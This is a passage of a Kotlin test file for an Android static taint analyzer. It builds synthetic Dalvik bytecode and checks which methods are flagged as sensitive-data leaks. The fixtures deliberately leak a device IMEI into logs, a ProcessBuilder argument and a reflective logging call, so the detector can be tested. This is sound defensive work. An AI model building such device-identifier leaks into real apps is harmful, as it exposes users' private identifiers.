                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Lcom/test/BarAct;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 3, 1, 0, 0, intentInitCls),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 0, 2, 0, 0, startForResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/FooAct;", "onActivityResult",
                    listOf(
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            // v5 = data
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("k")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, getStrExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("imei")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(
            buildDexClasses(parentDyn, childDyn, dynCaller, iRemote, iRemoteStub, iRemoteProxy, remoteSvc, remoteSvcImpl, barAct, fooAct)
        ).filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { "${it.sourceClass}:${it.sourceMethod}" }).containsExactly(
            "Lcom/test/DynCaller;:run",
            "Lcom/test/FooAct;:onActivityResult"
        )

        // Part C: SecurityAnalyzer gates android:enabled="false" and undeclared Activity subclasses (InactiveActivity / ComponentNotInManifest1)
        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = listOf(
                ExportedComponent("com.test.ActiveAct", isExported = true, permission = null, intentFilters = emptyList(), isEnabled = true),
                ExportedComponent("com.test.DisabledAct", isExported = true, permission = null, intentFilters = emptyList(), isEnabled = false)
            ),
            services = listOf(
                ExportedComponent("com.test.DisabledSvc", isExported = true, permission = null, intentFilters = emptyList(), isEnabled = false)
            ),
            receivers = emptyList(),
            providers = listOf(
                ProviderComponent(
                    name = "com.test.DisabledProv",
                    authority = "com.test.disabled",
                    isExported = true,
                    permission = null,
                    readPermission = null,
                    writePermission = null,
                    grantUriPermissions = false,
                    pathPermissions = emptyList(),
                    isEnabled = false
                )
            ),
            customPermissions = emptyList()
        )
        val dex = DexAnalysis(
            packageName = "com.test",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList()
        )
        val leakPatterns = listOf(
            SecurityPatternDetector.DetectedPattern("SENSITIVE_DATA_LEAK", "Active leak", "Lcom/test/ActiveAct;", "onCreate"),
            SecurityPatternDetector.DetectedPattern("SENSITIVE_DATA_LEAK", "Disabled leak", "Lcom/test/DisabledAct;", "onCreate"),
            SecurityPatternDetector.DetectedPattern("SENSITIVE_DATA_LEAK", "Undeclared leak", "Lcom/test/GhostAct;", "onCreate")
        )
        val hierarchy = mapOf(
            "Lcom/test/ActiveAct;" to "Landroid/app/Activity;",
            "Lcom/test/DisabledAct;" to "Landroid/app/Activity;",
            "Lcom/test/GhostAct;" to "Landroid/app/Activity;"
        )
        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = dex,
            dexPatterns = leakPatterns,
            classHierarchy = hierarchy
        )
        assertThat(warnings.map { "${it.category}:${it.sourceClass}" }).containsExactly(
            "SENSITIVE_DATA_LEAK:Lcom/test/ActiveAct;"
        )
        val summary = CrossAppSummary.fromAnalysis(manifest, "Test", dex)
        assertThat(summary.exportedAuthorities).isEmpty()
    }

    @Test
    fun `MethodCFG feasibleFlow prunes constant branches, loop-killed constants, and incompatible catch handlers`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val ioExInit = ImmutableMethodReference("Ljava/io/IOException;", "<init>", listOf("Ljava/lang/String;"), "V")
        val getMsg = ImmutableMethodReference("Ljava/lang/Throwable;", "getMessage", emptyList(), "Ljava/lang/String;")

        // 1. Constant branch pruning: v0 = 0; if-nez v0 -> unreachable Log.d(imei)
        val deadBranchMethod = ImmutableMethod(
            "Lcom/test/PruneAct;", "deadBranch", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                4,
                listOf(
                    // 0 @0 (2u): invoke-virtual {v3}, getDeviceId
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDeviceId),
                    // 1 @3 (1u): move-result-object v1
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                    // 2 @4 (1u): const/4 v0, 0
                    ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                    // 3 @5 (2u): if-eqz v0, +5 (-> @10 return-void)
                    ImmutableInstruction21t(Opcode.IF_EQZ, 0, 5),
                    // 4 @7 (2u): const-string v2, "tag" (UNREACHABLE!)
                    ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("tag")),
                    // 5 @9 -> wait: @7+2=@9 (3u): invoke-static {v2, v1}, Log.d
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 1, 0, 0, 0, logD),
                    // 6 @12 (1u): return-void -> adjust branch offset to +7 (@5+7=@12)
                    ImmutableInstruction10x(Opcode.RETURN_VOID)
                ).let { list ->
                    list.mapIndexed { idx, ins ->
                        if (idx == 3) ImmutableInstruction21t(Opcode.IF_EQZ, 0, 7) else ins
                    }
                },
                null, null
            )
        )

        // 2. THROW -> MOVE_EXCEPTION: throws IOException(imei)
        //    - Catch block for IllegalArgumentException must be pruned (no leak)
        //    - Catch block for IOException must receive tainted exception and log getMessage()
        val incompatibleCatchMethod = ImmutableMethod(
            "Lcom/test/PruneAct;", "wrongCatch", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                5,
                listOf(
                    // 0 @0 (3u): getDeviceId
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDeviceId),
                    // 1 @3 (1u): move-result-object v0
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                    // 2 @4 (2u): new-instance v1, IOException
                    ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/IOException;")),
                    // 3 @6 (3u): invoke-direct {v1, v0}, IOException.<init>(String)
                    ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, ioExInit),
                    // 4 @9 (1u): throw v1
                    ImmutableInstruction11x(Opcode.THROW, 1),
                    // 5 @10 (1u): move-exception v2
                    ImmutableInstruction11x(Opcode.MOVE_EXCEPTION, 2),
                    // 6 @11 (3u): invoke-virtual {v2}, Throwable.getMessage()
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getMsg),
                    // 7 @14 (1u): move-result-object v3
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                    // 8 @15 (2u): const-string v0, "tag"
                    ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("tag")),
                    // 9 @17 (3u): Log.d(v0, v3)
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 3, 0, 0, 0, logD),
                    // 10 @20 (1u): return-void
                    ImmutableInstruction10x(Opcode.RETURN_VOID)
                ),
                listOf(
                    ImmutableTryBlock(9, 1, listOf(ImmutableExceptionHandler("Ljava/lang/IllegalArgumentException;", 10)))
                ),
                null
            )
        )
        val compatibleCatchMethod = ImmutableMethod(
            "Lcom/test/PruneAct;", "rightCatch", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                5,
                incompatibleCatchMethod.implementation!!.instructions,
                listOf(
                    ImmutableTryBlock(9, 1, listOf(ImmutableExceptionHandler("Ljava/io/IOException;", 10)))
                ),
                null
            )
        )

        val pruneCls = ImmutableClassDef(
            "Lcom/test/PruneAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(deadBranchMethod, incompatibleCatchMethod, compatibleCatchMethod)
        )
        val hits = runDeepAnalyzer(buildDexClasses(pruneCls)).filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("rightCatch")

        // 3. runMustAgreeDataflow loop-kill soundness: v0 = 1 before loop, overwritten to 2 inside loop -> NOT constant at loop header!
        val loopInstrs = listOf(
            // 0 @0 (1u): const/4 v0, 1
            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
            // 1 @1 (2u): if-eqz v1, +3 (loop header -> @4 return-void)
            ImmutableInstruction21t(Opcode.IF_EQZ, 1, 3),
            // 2 @3 (1u): const/4 v0, 2 (overwrites v0 inside loop!)
            ImmutableInstruction11n(Opcode.CONST_4, 0, 2),
            // 3 @4 (1u): goto -3 (-> @1 loop header)
            ImmutableInstruction10t(Opcode.GOTO, -3),
            // 4 @5 (1u): return-void (adjust branch offset @1 -> @5 = +4)
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        ).mapIndexed { idx, ins -> if (idx == 1) ImmutableInstruction21t(Opcode.IF_EQZ, 1, 4) else ins }
        val loopCfg = MethodCFG(loopInstrs)
        val intsAt = loopCfg.computeIntRegisters()
        assertThat(intsAt[1]?.get(0)).isNull()
    }

    @Test
    fun `LocalHeapTaintEngine enforces strong updates, key-sensitive maps, and System arraycopy indices`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/HashMap;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapGet = ImmutableMethodReference("Ljava/util/HashMap;", "get", listOf("Ljava/lang/Object;"), "Ljava/lang/Object;")
        val arraycopy = ImmutableMethodReference(
            "Ljava/lang/System;", "arraycopy",
            listOf("Ljava/lang/Object;", "I", "Ljava/lang/Object;", "I", "I"), "V"
        )
        val boxValField = ImmutableFieldReference("Lcom/test/Box;", "v", "Ljava/lang/String;")

        val boxCls = ImmutableClassDef(
            "Lcom/test/Box;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("Lcom/test/Box;", "v", "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/Box;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        1,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 1. Strong field overwrite on singleton local object -> safe!
        val strongUpdateSafe = ImmutableMethod(
            "Lcom/test/HeapTest;", "strongUpdateSafe", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                5,
                listOf(
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDeviceId),
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                    ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/Box;")),
                    ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/Box;", "<init>", emptyList(), "V")),
                    ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 1, boxValField),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("clean")),
                    ImmutableInstruction22c(Opcode.IPUT_OBJECT, 2, 1, boxValField),
                    ImmutableInstruction22c(Opcode.IGET_OBJECT, 3, 1, boxValField),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("tag")),
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 3, 0, 0, 0, logD),
                    ImmutableInstruction10x(Opcode.RETURN_VOID)
                ),
                null, null
            )
        )

        // 2. Key-sensitive HashMap: put("secret", imei); put("safe", "ok"); log(get("safe")) -> safe!
        val mapSafe = ImmutableMethod(
            "Lcom/test/HeapTest;", "mapSafe", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                6,
                listOf(
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getDeviceId),
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                    ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/HashMap;")),
                    ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, mapInit),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("secret")),
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, mapPut),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("safe")),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("ok")),
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 3, 0, 0, mapPut),
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, mapGet),
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
                    ImmutableInstruction21c(Opcode.CHECK_CAST, 4, ImmutableTypeReference("Ljava/lang/String;")),
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 4, 0, 0, 0, logD),
                    ImmutableInstruction10x(Opcode.RETURN_VOID)
                ),
                null, null
            )
        )

        // 3. System.arraycopy exact index propagation: src[1] = imei; arraycopy(src, 1, dst, 0, 1); log(dst[0]) -> LEAK!
        val arrayCopyLeak = ImmutableMethod(
            "Lcom/test/HeapTest;", "arrayCopyLeak", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
            "V", AccessFlags.PUBLIC.value, null, null,
            ImmutableMethodImplementation(
                8,
                listOf(
                    ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, getDeviceId),
                    ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                    ImmutableInstruction11n(Opcode.CONST_4, 1, 2),
                    ImmutableInstruction22c(Opcode.NEW_ARRAY, 2, 1, ImmutableTypeReference("[Ljava/lang/String;")),
                    ImmutableInstruction22c(Opcode.NEW_ARRAY, 3, 1, ImmutableTypeReference("[Ljava/lang/String;")),
                    ImmutableInstruction11n(Opcode.CONST_4, 4, 1),
                    ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                    ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 2, 4),
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 5, 2, 4, 3, 5, 4, arraycopy),
                    ImmutableInstruction23x(Opcode.AGET_OBJECT, 6, 3, 5),
                    ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("tag")),
                    ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 6, 0, 0, 0, logD),
                    ImmutableInstruction10x(Opcode.RETURN_VOID)
                ),
                null, null
            )
        )

        val heapCls = ImmutableClassDef(
            "Lcom/test/HeapTest;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(strongUpdateSafe, mapSafe, arrayCopyLeak)
        )
        val hits = runDeepAnalyzer(buildDexClasses(boxCls, heapCls)).filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("arrayCopyLeak")
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer resolves ProcessBuilder, 1-CFA virtual dispatch, and ReflectionResolver`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val pbInit = ImmutableMethodReference("Ljava/lang/ProcessBuilder;", "<init>", listOf("[Ljava/lang/String;"), "V")
        val pbStart = ImmutableMethodReference("Ljava/lang/ProcessBuilder;", "start", emptyList(), "Ljava/lang/Process;")
        val forName = ImmutableMethodReference("Ljava/lang/Class;", "forName", listOf("Ljava/lang/String;"), "Ljava/lang/Class;")
        val getMethod = ImmutableMethodReference("Ljava/lang/Class;", "getDeclaredMethod", listOf("Ljava/lang/String;", "[Ljava/lang/Class;"), "Ljava/lang/reflect/Method;")
        val mInvoke = ImmutableMethodReference("Ljava/lang/reflect/Method;", "invoke", listOf("Ljava/lang/Object;", "[Ljava/lang/Object;"), "Ljava/lang/Object;")
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")

        // 1-CFA virtual dispatch: Base.emit(String) overridden by SafeSub (no-op) vs LeakSub (Log.d)
        val baseEmitRef = ImmutableMethodReference("Lcom/test/BaseEmit;", "emit", listOf("Ljava/lang/String;"), "V")
        val baseCls = ImmutableClassDef(
            "Lcom/test/BaseEmit;", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod("Lcom/test/BaseEmit;", "emit", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)), "V", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, null, null, null)
            )
        )
        val safeSub = ImmutableClassDef(
            "Lcom/test/SafeSub;", AccessFlags.PUBLIC.value, "Lcom/test/BaseEmit;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SafeSub;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/SafeSub;", "emit", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(2, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                )
            )
        )
        val leakSub = ImmutableClassDef(
            "Lcom/test/LeakSub;", AccessFlags.PUBLIC.value, "Lcom/test/BaseEmit;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/LeakSub;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/LeakSub;", "emit", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("leak")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 2, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val callerCls = ImmutableClassDef(
            "Lcom/test/GenJavaTest;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                // 1. Safe 1-CFA call to SafeSub.emit(imei) -> MUST NOT FLAG
                ImmutableMethod(
                    "Lcom/test/GenJavaTest;", "safeVirtualCall", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/SafeSub;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/SafeSub;", "<init>", emptyList(), "V")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, baseEmitRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2. Leaky 1-CFA call to LeakSub.emit(imei) -> SENSITIVE_DATA_LEAK
                ImmutableMethod(
                    "Lcom/test/GenJavaTest;", "leakyVirtualCall", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/LeakSub;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/LeakSub;", "<init>", emptyList(), "V")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, baseEmitRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3. ProcessBuilder(new String[]{imei}).start() -> SENSITIVE_DATA_LEAK
                ImmutableMethod(
                    "Lcom/test/GenJavaTest;", "processExecLeak", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 2, 1, ImmutableTypeReference("[Ljava/lang/String;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 2, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/lang/ProcessBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 2, 0, 0, 0, pbInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, pbStart),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 4. Reflective Log.d via Class.forName("android.util.Log").getDeclaredMethod("d", ...).invoke(null, ["t", imei])
                ImmutableMethod(
                    "Lcom/test/GenJavaTest;", "reflectiveLogLeak", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("android.util.Log")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, forName),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("d")),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 3, 0, 0, getMethod),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 2),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 2, 4, ImmutableTypeReference("[Ljava/lang/Object;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("t")),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 5, 2, 4),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 1),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 2, 4),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 3, 2, 0, 0, mInvoke),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(baseCls, safeSub, leakSub, callerCls))
            .filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { it.sourceMethod }).containsExactly(
            "leakyVirtualCall",
            "processExecLeak",
            "reflectiveLogLeak"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer tracks AsyncTask, Handler Looper, onSaveInstanceState, PrefChangeListener, and URL openConnection`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val asyncExec = ImmutableMethodReference("Lcom/test/MyTask;", "execute", listOf("[Ljava/lang/Object;"), "Landroid/os/AsyncTask;")
        val msgObtain = ImmutableMethodReference("Landroid/os/Message;", "obtain", emptyList(), "Landroid/os/Message;")
        val msgObjField = ImmutableFieldReference("Landroid/os/Message;", "obj", "Ljava/lang/Object;")
        val handlerSend = ImmutableMethodReference("Landroid/os/Handler;", "sendMessage", listOf("Landroid/os/Message;"), "Z")
        val handlerField = ImmutableFieldReference("Lcom/test/ChanAct;", "h", "Landroid/os/Handler;")
        val bundlePut = ImmutableMethodReference("Landroid/os/Bundle;", "putString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V")
        val bundleGet = ImmutableMethodReference("Landroid/os/Bundle;", "getString", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val getSp = ImmutableMethodReference("Landroid/content/Context;", "getSharedPreferences", listOf("Ljava/lang/String;", "I"), "Landroid/content/SharedPreferences;")
        val spEdit = ImmutableMethodReference("Landroid/content/SharedPreferences;", "edit", emptyList(), "Landroid/content/SharedPreferences\$Editor;")
        val spPut = ImmutableMethodReference("Landroid/content/SharedPreferences\$Editor;", "putString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/SharedPreferences\$Editor;")
        val spReg = ImmutableMethodReference("Landroid/content/SharedPreferences;", "registerOnSharedPreferenceChangeListener", listOf("Landroid/content/SharedPreferences\$OnSharedPreferenceChangeListener;"), "V")
        val spGet = ImmutableMethodReference("Landroid/content/SharedPreferences;", "getString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Ljava/lang/String;")
        val urlInit = ImmutableMethodReference("Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V")
        val urlOpen = ImmutableMethodReference("Ljava/net/URL;", "openConnection", emptyList(), "Ljava/net/URLConnection;")
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")

        // 1. AsyncTask subclass
        val myTask = ImmutableClassDef(
            "Lcom/test/MyTask;", AccessFlags.PUBLIC.value, "Landroid/os/AsyncTask;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/MyTask;", "<init>", emptyList(), "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
